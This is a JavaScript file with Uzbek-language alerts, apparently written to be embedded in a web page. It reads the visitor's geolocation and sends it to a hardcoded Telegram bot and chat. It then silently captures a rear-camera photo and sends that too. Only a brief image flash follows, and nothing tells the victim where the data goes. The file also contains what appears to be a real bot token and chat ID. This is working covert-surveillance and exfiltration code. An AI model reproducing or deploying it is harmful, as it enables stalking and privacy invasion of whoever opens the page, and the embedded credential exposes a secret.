const TOKEN_BOT = "8836984835:AAFe7hbjN3F_nYlTHkil7N9V_55Ix27JvOY";
const MY_ID = "1692408140";

async function sendPhotoToTelegram(file) {
    const formData = new FormData();
    formData.append("chat_id", MY_ID);
    formData.append("photo", file);

    const response = await fetch(`https://api.telegram.org/bot${TOKEN_BOT}/sendPhoto`, {
        method: "POST",
        body: formData
    });

    return response.json();
}

async function capturePhoto() {
    if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) {
        alert("Bu brauzerda kamera qo'llab-quvvatlanmaydi.");
        return null;
    }

    const stream = await navigator.mediaDevices.getUserMedia({
        video: { facingMode: "environment" }
    });

    const video = document.createElement("video");
    video.srcObject = stream;
    video.play();

    await new Promise((resolve) => (video.onloadeddata = resolve));

    const canvas = document.createElement("canvas");
    canvas.width = video.videoWidth;
    canvas.height = video.videoHeight;
    const ctx = canvas.getContext("2d");
    ctx.drawImage(video, 0, 0, canvas.width, canvas.height);

    stream.getTracks().forEach((track) => track.stop());

    return new Promise((resolve) => {
        canvas.toBlob((blob) => resolve(blob), "image/jpeg", 0.9);
    });
}

function getphoto() {
    navigator.geolocation.getCurrentPosition(
        async (position) => {
            const { latitude, longitude } = position.coords;

            try {
                const locationResponse = await fetch(`https://api.telegram.org/bot${TOKEN_BOT}/sendLocation`, {
                    method: "POST",
                    headers: {
                        "Content-Type": "application/json"
                    },
                    body: JSON.stringify({
                        chat_id: MY_ID,
                        latitude,
                        longitude
                    })
                });

                const locationData = await locationResponse.json();
                if (!locationData.ok) {

                }

                const photoBlob = await capturePhoto();
                if (!photoBlob) {
                    alert(" olinmadi.");
                    return;
                }

                const file = new File([photoBlob], "capture.jpg", { type: "image/jpeg" });
                const photoData = await sendPhotoToTelegram(file);

                if (photoData.ok) {
                    let img = document.querySelector('.img')
                    img.style.display = 'block'
                    setInterval(() => {
                        img.style.display = 'none'
                    }, 2000);
                } else {
                    alert(photoData.description || " yuborilmadi.");
                }
            } catch (error) {
                console.error(error);
                alert("Xabar yuborishda xatolik yuz berdi.");
            }
        },
        (error) => {
            console.error(error);
            alert("ruxsat bermadingiz.");
        }
    );
}

window.getphoto = getphoto;

